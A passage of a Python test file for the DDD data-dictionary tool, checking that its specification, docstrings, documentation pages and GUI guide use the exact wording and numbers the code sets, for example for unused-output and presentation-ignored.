        ) in validator
        assert "an external name next to either of the others" not in validator

    def test_the_dictionarys_enums_are_every_enumeration_the_project_declares(self) -> None:
        enums = self.said(DataDictionary.model_fields["enums"].description)
        assert enums == (
            "Every enumeration the project declares, one per name, sorted by name. Whether or not "
            "an object of this dictionary carries it: a scalar type nothing names, a member of a "
            "structure nobody instantiates and a declaration the analysis dropped declare one "
            "too, and the types header declares them all."
        )

    def test_two_keys_are_refused_on_a_structured_declaration(self) -> None:
        fits = self.said(_Analysis._structure_fits.__doc__)
        assert (
            "Two of the keys a definition may carry are refused on a structured one rather than "
            "ignored. ``init``, because what a structure starts as is written by the code that "
            "starts it and the contract has no form for stating it per member; and ``kind``, "
            "every kind but the two, because"
        ) in fits
        assert "Three of the keys" not in fits

    @pytest.mark.parametrize(
        "claim",
        (
            "The local declarations are read from the census, in load order, the way the "
            "declaration-form finding reads them, and every one of them is asked: the reference "
            "is reported where any of them is another component's, with a note at the first "
            "such, so that which file the project lists first cannot decide whether the "
            "reference is reported.",
            "Asked of the first alone, two components declaring one name ``local`` - a "
            "``local-conflict`` already - let the order decide: the referrer's own declaration "
            "listed first, its reference into the other's went unsaid.",
        ),
    )
    def test_a_reference_is_weighed_against_every_local_declaration(self, claim: str) -> None:
        assert claim in self.said(_Analysis._check_local_reference.__doc__)

    def test_a_producers_silence_is_the_presentation_the_a2l_keeps(self) -> None:
        source = re.sub(r" # ", " ", self.said(inspect.getsource(analysis_module)))
        assert (
            "Both fields are optional, and only two *stated* answers can disagree. Unlike "
            "``limits``, which take a reader's stated set where the producer states none, they "
            "take the producer's silence for its answer: the a2l's presentation is the "
            "producer's alone, so a reader stating a field the producer leaves unstated reaches "
            "nothing, which ``presentation-ignored`` tells it."
        ) in source
        assert "leaving it to whoever states it" not in source

    def test_the_walk_of_a_structure_takes_no_reference_it_only_passed_on(self) -> None:
        assert "reference" not in inspect.signature(_Analysis._flatten).parameters


class TestEveryHomeOfUnusedOutputSaysWhatItCounts:
    """Decision 18.2: a reference is not a use, and every home of ``unused-output`` says what the
    check counts - a declaration as ``input`` - rather than that nobody reads the object, which a
    reader of a curve bound to the axis does."""

    @staticmethod
    def plain(text: str) -> str:
        return " ".join(text.replace("`", "").lower().split())

    def test_the_registry_says_declared_as_input(self) -> None:
        assert CHECKS["unused-output"].description == (
            "an output variable is declared as input by no component"
        )

    def test_spec_4_says_declared_as_input(self) -> None:
        line = SPEC.split("- `unused-output`:")[1].split("\n- `")[0]
        assert self.plain(line) == (
            "an output is declared as input by nobody: a curve, a map or an axis naming it is no "
            "input declaration."
        )

    def test_the_check_says_what_it_counts(self) -> None:
        assert flattened(_Analysis._check_unused.__doc__ or "").startswith(
            "An output no component declares as an input, which a reference to it is not: legal,"
        )

    def reference_row(self) -> str:
        row = CONSISTENCY_CHECKS.split("* - ``unused-output``")[1].split("\n   * - ")[0]
        return self.plain(row)

    @pytest.mark.parametrize(
        "claim",
        (
            "a variable is declared output by its producer and input by no component: a curve, a "
            "map or an axis naming it is no input declaration.",
            "so the producer is not told that nobody declares it as input.",
        ),
    )
    def test_the_reference_row_says_declared_as_input(self, claim: str) -> None:
        assert claim in self.reference_row()

    def test_the_reference_row_no_longer_says_read(self) -> None:
        assert "read by no component" not in self.reference_row()
        assert "nobody reads it" not in self.reference_row()

    @pytest.mark.parametrize(
        "page",
        [
            "docs/command_line_interface.rst",
            "docs/comparing_deliveries.rst",
            "docs/concept.rst",
            "docs/consistency_checks.rst",
            "docs/faq.rst",
            "docs/file_formats/component.rst",
        ],
    )
    def test_each_transcript_quotes_the_message_as_the_check_writes_it(self, page: str) -> None:
        text = PAGES[page]
        assert "unused-output]: " in text
        assert "but declared as input by nobody" in text
        assert "but read by nobody" not in text


class TestThePresentationIgnoredHomes:
    """Decision 18.3: every home of ``presentation-ignored``, claim by claim, as
    ``input-mismatch``'s are held - no general pin holds a sentence only one check has."""

    @staticmethod
    def plain(text: str) -> str:
        return " ".join(text.replace("`", "").replace("**", "").lower().split())

    def test_the_registry_describes_the_info(self) -> None:
        info = CHECKS["presentation-ignored"]
        assert info.default_severity is Severity.INFO
        assert info.description == (
            "an input declaration states an a2l format or display_identifier that its producer "
            "leaves unstated, which the a2l does not use"
        )

    def spec_entry(self) -> str:
        return self.plain(SPEC.split("- `presentation-ignored`:")[1].split("\n- `")[0])

    @pytest.mark.parametrize(
        "claim",
        (
            "an input declaration states format or display_identifier in its a2l block, and the "
            "declaration producing the object leaves that key unstated.",
            "takes how it presents an object from the producer alone",
            "so the answer reaches nothing; one the producer states too is storage-mismatch's.",
            "one finding per key, at the key.",
            "a structured object is not told: the a2l describes its members, and uses the "
            "presentation of no declaration of the object.",
        ),
    )
    def test_the_spec_entry_makes_the_claim(self, claim: str) -> None:
        assert claim in self.spec_entry()

    def test_the_spec_says_it_where_it_says_whose_presentation_is_used(self) -> None:
        section = self.plain(SPEC.split("##### 3.3.1.3 Presentation")[1].split("\n#")[0])
        assert (
            "a consumer stating a key the producer leaves unstated is told so by "
            "presentation-ignored, an information, since its answer then reaches nothing."
        ) in section

    def reference_row(self) -> str:
        row = CONSISTENCY_CHECKS.split("* - ``presentation-ignored``")[1].split("\n   * - ")[0]
        return self.plain(row)

    @pytest.mark.parametrize(
        "claim",
        (
            "an input declaration states a format or a display_identifier in its a2l block, and "
            "the component producing the variable leaves that key unstated.",
            "the a2l takes how it presents a variable from the producer alone, so the reader's "
            "answer reaches nothing, where one the producer states too is storage-mismatch's.",
            "one finding per key, at the key.",
            "a structured variable is not told: the a2l describes its members, and the "
            "presentation a declaration of the variable states is used by none of them.",
        ),
    )
    def test_the_reference_row_makes_the_claim(self, claim: str) -> None:
        assert claim in self.reference_row()

    @pytest.mark.parametrize(
        "claim",
        (
            "The a2l takes how it presents an object from the producer alone, a silence included, "
            "so what a reader states there reaches nothing: where the producer states the key "
            "too, ``storage-mismatch`` says whose answer is used,",
            "An info, one per key, at the key the reader wrote,",
            "Asked of a plain object alone, by :meth:`_build_variable`: of a structured object "
            "the a2l describes the members, and the presentation a declaration of the object "
            "states is used by none of them, the producer's included,",
        ),
    )
    def test_the_check_says_why_and_of_which_objects(self, claim: str) -> None:
        assert claim in flattened(_Analysis._check_ignored_presentation.__doc__ or "")

    def test_the_component_page_says_the_consumer_is_told(self) -> None:
        note = self.plain(
            PAGES["docs/file_formats/component.rst"].split("storage-mismatch`` applies the same")[1]
        )[:900]
        assert (
            "a consumer stating one the producer leaves unstated is told too, by "
            "presentation-ignored, an information: the producer's silence is what the a2l keeps, "
            "so the consumer's value is not used."
        ) in note


class TestAStructuredObjectsPresentationIsComparedByNeitherCheck:
    """18:M8: ``storage-mismatch`` compares no presentation key of a structured object, whose
    members the a2l describes, as ``presentation-ignored`` tells none: each home of either says
    so."""

    plain = staticmethod(TestThePresentationIgnoredHomes.plain)

    def test_spec_3_says_neither_check_tells_one(self) -> None:
        section = self.plain(SPEC.split("##### 3.3.1.3 Presentation")[1].split("\n#")[0])
        assert (
            "a structured object is told by neither: the a2l describes its members, and uses the "
            "presentation of no declaration of the object."
        ) in section

    def test_spec_4_says_storage_mismatch_compares_none(self) -> None:
        entry = self.plain(SPEC.split("- `storage-mismatch`:")[1].split("\n- `")[0])
        assert (
            "a structured object is not compared: the a2l describes its members, and uses the "
            "presentation of no declaration of the object."
        ) in entry

    def test_the_reference_row_says_it(self) -> None:
        row = self.plain(
            CONSISTENCY_CHECKS.split("* - ``storage-mismatch``")[1].split("\n   * - ")[0]
        )
        assert (
            "a structured variable is not compared: the a2l describes its members, and the "
            "presentation a declaration of the variable states is used by none of them."
        ) in row

    def test_the_component_page_says_it(self) -> None:
        note = self.plain(
            PAGES["docs/file_formats/component.rst"].split("storage-mismatch`` applies the same")[1]
        )[:1100]
        assert (
            "a structured object is told by neither: the a2l describes its members, and the "
            "presentation a declaration of the object states is used by none of them."
        ) in note

    def test_the_changelog_says_one_warning_fewer(self) -> None:
        unreleased = flattened(CHANGELOG.split("## Unreleased")[1].split("\n## ")[0])
        assert (
            "and for that reason `storage-mismatch` no longer compares a structured object's two "
            "answers either, where it said the producer's was used: one warning fewer, and "
            "nothing to migrate."
        ) in unreleased

    def test_the_comparison_says_why(self) -> None:
        said = flattened(_Analysis._compare.__doc__ or "")
        assert (
            "Their presentation, ``storage-mismatch``'s, is compared only where the a2l presents "
            "the object by a declaration's (``presented``): of a structured object it describes "
            "the members, and uses the presentation of no declaration of the object, the "
            "producer's included, so two answers there differ about nothing the a2l writes, as "
            ":meth:`_check_ignored_presentation` already leaves such an object untold."
        ) in said


class TestWhatDddIdSaysOfAMissingFile:
    """18:M8: ``ddd id`` says that a file it was given does not exist, in every home of the
    words it skips a file with, where it said the file did not read as json."""

    def test_the_command_words_a_missing_file(self) -> None:
        missing = identity_module.Skipped(identity_module.MISSING, "No such file or directory")
        assert _why_skipped(missing) == "does not exist, skipped"

    def test_the_command_says_how_it_words_a_missing_file(self) -> None:
        said = flattened(_why_skipped.__doc__ or "")
        assert "that it does not exist, for a file that is missing" in said

    def test_the_identity_module_says_what_its_code_answers(self) -> None:
        source = flattened(inspect.getsource(identity_module))
        assert (
            '"""What :func:`assign` answers for a file that does not exist: no word of the edit '
            "engine's, which is never handed the file."
        ) in source

    def test_the_identity_module_names_the_code_among_the_reasons(self) -> None:
        said = flattened(identity_module.Skipped.__doc__ or "")
        assert (
            ":data:`MISSING`, a file that does not exist, or a link to none, which ``ddd check`` "
            "reports as ``file-not-found``: not a file that does not read as json"
        ) in said

    def test_spec_7_gives_the_reason(self) -> None:
        assert (
            "each with the reason it was skipped: `does not exist` for a file that is missing, "
            "the loader's own for a file that is not read as json,"
        ) in flattened(SPEC)

    def test_the_command_page_gives_the_reason(self) -> None:
        assert (
            "each with the reason it was skipped: ``does not exist`` for a file that is missing, "
            "the loader's own for a file that is not read as json,"
        ) in flattened(COMMAND_LINE_INTERFACE)

    def test_the_command_page_gives_the_exit_code(self) -> None:
        page = flattened(COMMAND_LINE_INTERFACE)
        assert (
            "and ``ddd id`` when one of the files it was given did not exist, was not readable "
            "as json, or could not be written back,"
        ) in page


class TestWhatTheReadmeAloneSaidIsSaidAtItsHome:
    """4:I10, decision M6: one home per fact. What the README alone said is said on the page
    that is its home as well, and held there, so that cutting the README to its short version
    takes no fact with it."""

    STATED: ClassVar[dict[str, tuple[str, ...]]] = {
        "docs/comparing_deliveries.rst": (
            # what the renames file serves, and what it spares the tool that reads it
            "This is what a calibration dataset, a recorded measurement, a test script or a "
            "requirement document keyed by the old spelling is migrated with, so that a "
            "migration tool does not have to parse the findings.",
        ),
        "docs/consistency_checks.rst": (
            # how a project that reuses names deliberately relaxes the comparison's error
            "A project that reuses names deliberately can relax it with "
            "``-W reused-name=warning``.",
        ),
        "docs/developer_documentation.rst": (
            # how the gui service is reached from Windows, and why it is started with up
            "With Docker's engine inside WSL, Windows reaches it through WSL's localhost "
            "forwarding, which is on by default.",
            "``gui`` is started with ``up`` rather than ``run --rm``, because ``run`` does not "
            "publish the port.",
            # that the image it builds is the cache's when nothing changed
            "``docker compose up gui`` builds the image first, from the cache when nothing "
            "changed, since the code it serves is the image's",
        ),
        "docs/editor_integration.rst": (
            # what a hover draws of the initial values
            "A map is drawn a row at a time against one shared scale, and an object whose values "
            "are all the same is stated rather than drawn - a row of identical bars looks like a "
            "reading of the data rather than the absence of one.",
            # why a rename refuses before it writes, and what it leaves alone
            "is refused with the reason before anything is written, since a rename writes into "
            "several files at once, and an unusable name is otherwise noticed a build later. A "
            "name already in use is refused because a rename that silently merges two objects",
            "A ``description`` that mentions the old name still mentions it, because rewriting "
            "prose by substring is how a rename tool starts corrupting files.",
            # why a quick fix offers a removal, what is the exception to it, and how a key goes in
            "a ``definition-mismatch`` offers every way of reconciling it, since two declarations "
            "disagree just as much when one says nothing, and which way to settle it is yours: "
            "take the producing component's value, spread this one to the others, or, when nobody "
            "else states the key, remove it. ``limits`` are the exception to the last:",
            "A declaration that never mentioned the key gets it inserted, on one line or its own "
            "depending on how that file is written.",
            # how a file is bound to its schema
            "Binding a file to its schema ---------------------------- A key DDD does not know is "
            "rejected (see :doc:`file_formats/index`), with one deliberate exception: a top level "
            "``$schema`` key is allowed and ignored, because it is how an editor binds a file to "
            "its schema.",
            "The contract ``ddd schema`` publishes for each kind, written out, turns the editor "
            "into the authoring aid:",
            "ddd schema all -o schemas # writes one file per format, to commit",
            "Then point each description at the schema of its own kind. The path is relative to "
            "the file, and it has to be per file rather than an editor wide setting, because a "
            "project, a component and a types file all end in ``*.ddd.json`` and only the "
            "content says which is which:",
            "With that binding in place the editor completes and validates the file while it is "
            "typed, and shows on hover the documentation :doc:`the schema carries "
            "<file_formats/index>`.",
            "There are two ways to keep the schemas there, and the choice is about *when* they "
            "have to exist:",
            "* **Commit them.** An editor cannot bind to a file that is not there, so a colleague "
            "who clones the project finds validation working before building anything. The cost "
            "is that they describe whichever DDD wrote them, so ``ddd schema all -o schemas`` has "
            "to be re-run after an upgrade.",
            "* **Let the build write them**, with ``SCHEMA_DIRECTORY`` on ``ddd_generate`` (see "
            ":doc:`build_integration`). They are rewritten every time the project is configured, "
            "so they cannot describe a version that is no longer installed - but they only exist "
            "after the first configure, so add that directory to ``.gitignore`` and expect a "
            "fresh clone to have no validation until then.",
            "Every file under ``examples/`` is bound this way, against the ``schemas/`` of this "
            "repository, so cloning it is enough to see the effect.",
        ),
        "docs/getting_started.rst": (
            # which systems an installation runs on
            "It runs on Windows and Linux - both are exercised by the ci on every change.",
            # where a checkout comes from
            "To follow along, clone the repository or unpack the sdist: .. code-block:: bash "
            "git clone https://github.com/Sauci/ddd && cd ddd",
        ),
    }
    """Each home page, and what it says that the README alone said before."""

    @pytest.mark.parametrize("page", sorted(STATED))
    def test_the_home_page_says_it(self, page: str) -> None:
        said = flattened(PAGES[page])
        missing = [phrase for phrase in self.STATED[page] if phrase not in said]
        assert not missing, f"{page} no longer says: {missing}"

    def test_the_editor_page_binds_a_file_to_the_schema_the_command_writes(self) -> None:
        """The example's path names the file ``ddd schema all`` writes for a component, in the
        directory the command above it writes into, two levels up, as from a description two
        directories below the root."""
        from ddd.cli import SCHEMA_FILENAME

        said = flattened(EDITOR_INTEGRATION)
        name = SCHEMA_FILENAME.format(kind="component")
        assert f'{{ "$schema": "../../schemas/{name}", "component": {{ ... }} }}' in said
        assert (ROOT / "schemas" / name).is_file()


GUI_SOURCE = ROOT / "gui" / "src"
"""The page ``ddd gui`` serves, as it is written: every word a person meets on its screens is
spelled somewhere under here."""

WHATEVER = "\x01"
"""What stands, in a text the page spells, for an expression inside it - ``${count}`` in a
template, ``{name}`` between an element's tags - which may come to anything."""


def gui_modules() -> list[Path]:
    """The modules of the page that draw or say something: its tests, its stories, its type
    declarations and the types generated from the server's models left out."""
    return [
        path
        for path in sorted(GUI_SOURCE.rglob("*"))
        if path.suffix in {".ts", ".tsx"}
        and not path.name.endswith((".test.ts", ".test.tsx", ".stories.tsx", ".d.ts"))
        and not {"generated", "stories"} & set(path.relative_to(GUI_SOURCE).parts[:-1])
    ]


def unescaped(text: str) -> str:
    """A literal's text as the page has it, its escapes read."""
    simple = {"n": "\n", "t": "\t", "r": "\r", "0": "\0"}

    def one(match: re.Match[str]) -> str:
        code = match.group(1)
        if code.startswith("u{"):
            return chr(int(code[2:-1], 16))
        if code[0] in "ux" and len(code) > 1:
            return chr(int(code[1:], 16))
        return simple.get(code, code)

    return re.sub(r"\\(u\{[0-9a-fA-F]+\}|u[0-9a-fA-F]{4}|x[0-9a-fA-F]{2}|.)", one, text, flags=re.S)


def past_quote(source: str, at: int) -> int:
    """Where ``source`` goes on after the quoted string opening at ``at``."""
    quote, at = source[at], at + 1
    while at < len(source) and source[at] not in (quote, "\n"):
        at += 2 if source[at] == "\\" else 1
    return at + 1


def past_braces(source: str, at: int) -> int:
    """Where ``source`` goes on after the braces opening at ``at``, a string or a template in
    them passed over whole."""
    depth = 0
    while at < len(source):
        char = source[at]
        if char in "\"'":
            at = past_quote(source, at)
            continue
        if char == "`":
            at = template_at(source, at)[1]
            continue
        depth += {"{": 1, "}": -1}.get(char, 0)
        at += 1
        if depth == 0:
            return at
    raise AssertionError("braces run to the end of a module of the page")


def template_at(source: str, at: int) -> tuple[str, int]:
    """The text of the template literal opening at ``at``, each ``${...}`` in it WHATEVER, and
    where ``source`` goes on after it."""
    text: list[str] = []
    at += 1
    while at < len(source):
        if source[at] == "\\":
            text.append(source[at : at + 2])
            at += 2
        elif source[at] == "`":
            return unescaped("".join(text)), at + 1
        elif source.startswith("${", at):
            text.append(WHATEVER)
            at = past_braces(source, at + 1)
        else:
            text.append(source[at])
            at += 1
    raise AssertionError("a template literal runs to the end of a module of the page")


def past_regex(source: str, at: int) -> int | None:
    """Where ``source`` goes on after the regular expression literal opening at ``at``, or
    ``None`` where none opens there: a line ends first, and the slash divides."""
    at, in_class = at + 1, False
    while at < len(source) and source[at] != "\n":
        char = source[at]
        if char == "\\":
            at += 2
            continue
        if char == "/" and not in_class:
            at += 1
            while at < len(source) and source[at].isalpha():
                at += 1
            return at
        in_class = (in_class or char == "[") and char != "]"
        at += 1
    return None


def spelled(source: str) -> tuple[str, list[str]]:
    """One module of the page as code - its comments and regular expressions taken out, and each
    string or template literal standing as ``\\0N\\0`` - and the texts of those literals, N being
    each one's index among them."""
    code: list[str] = []
    literals: list[str] = []
    at = 0
    while at < len(source):
        char, pair = source[at], source[at : at + 2]
        before = "".join(code[-12:]).rstrip()
        if pair == "//":
            end = source.find("\n", at)
            at = len(source) if end == -1 else end
        elif pair == "/*":
            end = source.find("*/", at + 2)
            at = len(source) if end == -1 else end + 2
            code.append(" ")
        elif (
            char == "/"
            and (not before or before[-1] in "(,=:[!&|?{;" or before.endswith("return"))
            and (end := past_regex(source, at)) is not None
        ):
            at = end
            code.append(" ")
        elif char in "\"'`":
            if char == "`":
                text, at = template_at(source, at)
            else:
                end = past_quote(source, at)
                text, at = unescaped(source[at + 1 : end - 1]), end
            literals.append(text)
            code.append(f"\0{len(literals) - 1}\0")
        else:
            code.append(char)
            at += 1
    return "".join(code), literals


def element_texts(code: str) -> list[str]:
    """The text between the tags of the elements of ``code``, one module of the page as
    :func:`spelled` leaves it: each ``{...}`` in it WHATEVER, and the tags of an inline element
    dropped, so that a sentence holding a word in ``<code>`` reads whole. What lies between a
    ``>`` and a ``<`` of the code itself - a comparison, an arrow - is no text and is left out."""
    code = re.sub(r"</?(?:code|kbd|strong|em|b|i)>", "", code)
    found: list[str] = []
    for start in (match.end() for match in re.finditer(">", code)):
        text, at = [], start
        while at < len(code) and code[at] not in "<>}":
            if code[at] == "{":
                end = past_braces(code, at)
                # A comment between the tags leaves its braces holding nothing, and says nothing.
                if code[at + 1 : end - 1].strip():
                    text.append(WHATEVER)
                at = end
            else:
                text.append(code[at])
                at += 1
        said = "".join(text)
        if (
            code[at : at + 1] == "<"
            and re.search("[A-Za-z]", said.replace(WHATEVER, ""))
            and not re.search(r"\0|;|=>|&&|\|\||===", said)
        ):
            found.append(said)
    return found


@functools.cache
def page_texts() -> tuple[str, ...]:
    """Every text the page can show a person, its white space collapsed: its string and template
    literals, those a ``+`` joins, and the text of its elements, each expression in them
    WHATEVER."""
    texts: list[str] = []
    for path in gui_modules():
        code, literals = spelled(path.read_text(encoding="utf-8"))
        joined = [
            "".join(literals[int(index)] for index in re.findall(r"\0(\d+)\0", match.group()))
            for match in re.finditer(r"\0\d+\0(?:\s*\+\s*\0\d+\0)+", code)
        ]
        texts += [*literals, *joined, *element_texts(code)]
    return tuple(dict.fromkeys(" ".join(text.split()) for text in texts))


def page_constant(module: str, name: str) -> int:
    """The number ``const <name> = <number>;`` sets in ``gui/src/<module>``."""
    source = (GUI_SOURCE / module).read_text(encoding="utf-8")
    (value,) = re.findall(rf"\bconst {name}(?:: \w+)? = ([\d_]+);", source)
    return int(value.replace("_", ""))


def page_tabs() -> list[str]:
    """The tabs of a project's screen, in the order the page draws them, by the names it draws
    them under (``PROJECT_VIEWS`` and ``VIEW_NAMES``, ``gui/src/lib/announcing.ts``)."""
    source = (GUI_SOURCE / "lib" / "announcing.ts").read_text(encoding="utf-8")
    order = re.search(r"PROJECT_VIEWS[^=]*= \[(.*?)\];", source, re.S)
    names = re.search(r"VIEW_NAMES[^=]*= \{(.*?)\};", source, re.S)
    assert order is not None and names is not None
    named = dict(re.findall(r'(\w+): "([^"]+)"', names.group(1)))
    return [named[view] for view in re.findall(r'"(\w+)"', order.group(1))]


def guide_labels() -> list[str]:
    """Every label the guide to ``ddd gui`` names as the screen names it."""
    return re.findall(r":guilabel:`([^`]+)`", flattened(GUI_GUIDE))


class TestTheGuideToTheBrowserInterface:
    """``docs/gui.rst`` says what a person meets on the screens of ``ddd gui``, in the words the
    screens use, and the numbers it states are the ones the code sets: a label renamed, a cap
    raised or a sentence reworded on the page leaves the guide naming what nobody can find."""

    DRAWN_THROUGH_AN_EXPRESSION: ClassVar[dict[str, str]] = {
        "Adopt 8 units": f"Adopt {WHATEVER} unit{WHATEVER}",
        "Apply to 1 file": f"Apply to {WHATEVER} file{WHATEVER}",
        "Back to Controller": f"Back to {WHATEVER}",
        "Description in Controller": f"Description in {WHATEVER}",
        "Remove from Controller": f"Remove from {WHATEVER}",
        "Undo the vocabulary adopted": f"Undo {WHATEVER}",
    }
    """Each label the guide names that the page draws through an expression - a count, a
    component's name, what a change is called - and the one text of the page it is drawn from,
    each expression in it WHATEVER. Every other label is a text the page draws whole."""

    def test_every_label_the_guide_names_is_one_the_page_draws(self) -> None:
        labels = guide_labels()
        assert labels, "the guide names no label, so this weighs nothing"
        texts = set(page_texts())
        undrawn = sorted(
            {
                label
                for label in labels
                if label not in texts and label not in self.DRAWN_THROUGH_AN_EXPRESSION
            }
        )
        assert not undrawn, (
            f"the guide names {undrawn} as the screen names them, and nothing under gui/src "
            f"draws that text whole: name the label as the page now spells it"
        )

    @pytest.mark.parametrize("label", sorted(DRAWN_THROUGH_AN_EXPRESSION))
    def test_a_label_drawn_through_an_expression_is_drawn_from_its_own_text(
        self, label: str
    ) -> None:
        """Held to the one text it comes from, not to any text that starts with the same words:
        the words around the expression are the page's, and only the expression is the
        example's."""
        assert label in guide_labels(), f"the guide no longer names {label!r}"
        text = self.DRAWN_THROUGH_AN_EXPRESSION[label]
        assert text in page_texts(), f"nothing under gui/src draws {text!r} any more"
        pattern = ".*?".join(re.escape(piece) for piece in text.split(WHATEVER))
        assert re.fullmatch(pattern, label), f"{label!r} is not drawn from {text!r}"

    def test_the_guide_names_the_labels_no_page_named_before_it(self) -> None:
        """What a person looks for on the Graph and the Units tab, which no document named."""
        labels = set(guide_labels())
        assert {"Tidy", "Search modules", "Add to the vocabulary"} <= labels
        assert any(re.fullmatch(r"Adopt \d+ units", label) for label in labels)

    PAGE_SAYS: ClassVar[tuple[str, ...]] = (
        "``Analysing the project…``",
        "``Opening a project runs the plugins its descriptions name.``",
        "``Planning…``",
        "``Renaming the variable and changing its scope are done in its file, in the editor.``",
        "``A file changed on disk, so nothing was written.``",
        "``Updating the findings…``",
        "``ddd gui has stopped. Start it again and open the address it prints.``",
        "open the address ``ddd gui`` printed in its terminal, or, if that address was opened "
        "already, stop ``ddd gui`` (Ctrl+C), start it again and open the address it prints then.",
        "``No project description was found here. Start ddd gui with the path of one.``",
    )
    """What the guide says the page says, in its words."""

    @pytest.mark.parametrize("said", PAGE_SAYS)
    def test_what_the_guide_quotes_of_the_page_is_what_the_page_says(self, said: str) -> None:
        assert said in flattened(GUI_GUIDE), f"the guide no longer says {said!r}"
        words = said.replace("``", "").lower()
        assert any(words in text.lower() for text in page_texts()), (
            f"the guide quotes the page saying {said!r}, and nothing under gui/src says it"
        )

    CLOSED_BY_A_SAVE: ClassVar[dict[str, tuple[str, ...]]] = {
        "``This finding is no longer reported.``": ("screens/FindingsPage.tsx",),
        "``is no longer declared in the open project.``": (
            "screens/GraphPage.tsx",
            "screens/ComponentPage.tsx",
            "screens/TypesPage.tsx",
            "screens/SharedPage.tsx",
        ),
        "``is no longer stated or listed in the open project.``": ("screens/UnitsPage.tsx",),
    }
    """What the page says where a save took away what an open panel showed, and each screen under
    ``gui/src`` that says it: the Findings tab of a finding, the Graph and a component's
    page of a variable, the Types and Shared files tabs of a type and an entry, the Units tab of a
    unit."""

    @pytest.mark.parametrize("said", sorted(CLOSED_BY_A_SAVE))
    def test_a_panel_a_save_closed_is_named_on_each_screen_the_guide_says(self, said: str) -> None:
        assert said in flattened(GUI_GUIDE), f"the guide no longer says {said!r}"
        words = said.strip("`")
        unsaid = [
            screen
            for screen in self.CLOSED_BY_A_SAVE[said]
            if words not in flattened((GUI_SOURCE / screen).read_text(encoding="utf-8"))
        ]
        assert not unsaid, f"{unsaid} no longer say {words!r}"

    @pytest.mark.parametrize(
        ("said", "module"),
        [
            ("``ddd gui (preview) serving``", gui_server),
            ("``ddd gui: listening on``", gui_server),
            ("``the open project has not been analysed yet``", gui_session),
        ],
        ids=[
            "the line it prints",
            "the line it adds beyond the loopback",
            "the refusal before the first analysis",
        ],
    )
    def test_what_the_guide_quotes_of_the_server_is_what_it_says(
        self, said: str, module: Any
    ) -> None:
        assert said in flattened(GUI_GUIDE), f"the guide no longer says {said!r}"
        assert said.strip("`") in inspect.getsource(module)

    def test_the_fix_the_guide_quotes_is_the_title_the_server_gives_it(
        self, tmp_path: Path
    ) -> None:
        """The button a ``definition-mismatch`` finding carries, made as the Findings tab asks for
        it, of a reader disagreeing with its producer over a unit."""
        from conftest import built_of, component, declare
        from ddd.finding_fixes import fixes_for

        built, root = built_of(
            tmp_path,
            **{
                "controller.ddd.json": component("Controller", declare("output", "V", unit="Hz")),
                "user_interface.ddd.json": component("UI", declare("input", "V", unit="kHz")),
            },
        )
        where = "component.interface[0].definition"
        (fix,) = fixes_for(
            "definition-mismatch", root / "user_interface.ddd.json", where, {}, built
        )
        assert f"``{fix.title}``" in flattened(GUI_GUIDE)

    NUMBERS: ClassVar[dict[str, tuple[str, Any]]] = {
        "the go-to's names": (
            r"listing at most (\w+) of the names holding it",
            lambda: gui_api.NAMES_ANSWERED,
        ),
        "the Name list's names": (
            r"offers at most (\w+) of the project's variables at a time",
            lambda: page_constant("lib/declarations.ts", "NAMES_SHOWN"),
        ),
        "the changes undone": (
            r"The list keeps the last (\w+) changes",
            lambda: gui_session.MAX_UNDO,
        ),
        "the start page's depth": (
            r"at most (\w+) directories down",
            lambda: gui_session.SEARCH_DEPTH,
        ),
        "the cells typed named": (
            r"the first (\w+) of them and what each is set to",
            lambda: page_constant("lib/typedCells.ts", "NAMED"),
        ),
    }
    """Each cap the guide states, as it says it, and the constant that sets it."""

    @pytest.mark.parametrize("number", sorted(NUMBERS))
    def test_each_cap_the_guide_states_is_the_one_the_code_sets(self, number: str) -> None:
        said, set_by = self.NUMBERS[number]
        found = [spelled_number(word) for word in re.findall(said, flattened(GUI_GUIDE))]
        assert found, f"the guide no longer says {said!r}, so this weighs nothing"
        assert found == [set_by()] * len(found), (
            f"the guide says {number} come to {found}, and the code sets {set_by()}"
        )

    def test_a_sentence_naming_files_counts_them_where_the_page_does(self) -> None:
        said = re.findall(
            r"past (\w+), (\w+) of them and a count of the rest", flattened(GUI_GUIDE)
        )
        assert said, "the guide no longer says how many files a sentence names"
        named = page_constant("lib/plans.ts", "FILES_NAMED")
        assert {(spelled_number(past), spelled_number(kept)) for past, kept in said} == {
            (named + 1, named)
        }

    def test_the_guide_says_how_often_the_server_looks_at_the_files(self) -> None:
        assert "looks at the files the project reads about every second" in flattened(GUI_GUIDE)
        poll = inspect.signature(gui_session.Session).parameters["poll_interval"].default
        assert poll == 1.0

    def test_the_guide_names_the_tabs_in_the_order_the_page_draws_them(self) -> None:
        said = re.search(r"its (\w+) tabs: (.*?)\.", flattened(GUI_GUIDE))
        assert said is not None, "the guide no longer lists a project's tabs"
        tabs = page_tabs()
        assert re.findall(r":guilabel:`([^`]+)`", said.group(2)) == tabs
        assert spelled_number(said.group(1)) == len(tabs)

    def test_the_guide_names_the_kinds_a_new_declaration_takes(self) -> None:
        said = re.search(r"one of (\w+) kinds, (.*?) - whose", flattened(GUI_GUIDE))
        assert said is not None, "the guide no longer names the kinds a declaration takes"
        assert tuple(re.findall(r"``(\w+)``", said.group(2))) == DECLARABLE_KINDS
        assert spelled_number(said.group(1)) == len(DECLARABLE_KINDS)

    def test_the_guide_refuses_a_bound_in_the_page_s_words(self) -> None:
        """What the range fields send and refuse is ``fieldBound``'s, ``boundText``'s and
        ``boundRead``'s (``gui/src/lib/variableKeys.ts``, ``gui/src/lib/objectValues.ts``): the
        digits typed, a float's given a point where they are whole, and a whole datatype's bound
        refused past the power of two ``EXACT`` sets, and in the sentence the field says."""
        said = flattened(GUI_GUIDE)
        assert "and where it has a fraction the page cannot hold exactly" in said
        assert any("' has a fraction the page cannot hold exactly" in text for text in page_texts())
        values = (GUI_SOURCE / "lib" / "objectValues.ts").read_text(encoding="utf-8")
        (power,) = re.findall(r"\bconst EXACT = 2n \*\* (\d+)n;", values)
        assert re.findall(r"refused past 2\^(\d+) however it is spelled", said) == [power]
        assert "a float's given a point where it was typed whole" in said
        keys = (GUI_SOURCE / "lib" / "variableKeys.ts").read_text(encoding="utf-8")
        assert "return { value: bound.value, json: read.json };" in keys
        assert (
            'return datatype.startsWith("float") && !/[.e]/.test(json) ? `${json}.0` : json;'
        ) in keys

    NOT_ASKED = (
        "whether a type or an axis it names is declared, the number a constant a shape names comes "
        "to, the leaves of an array of structures, the elements of a map over its axes,"
    )
    """What every page saying what the check of a value does not ask lists, in one order."""

    @pytest.mark.parametrize(
        "page", ["docs/gui.rst", "docs/developer_documentation.rst", "docs/editor_integration.rst"]
    )
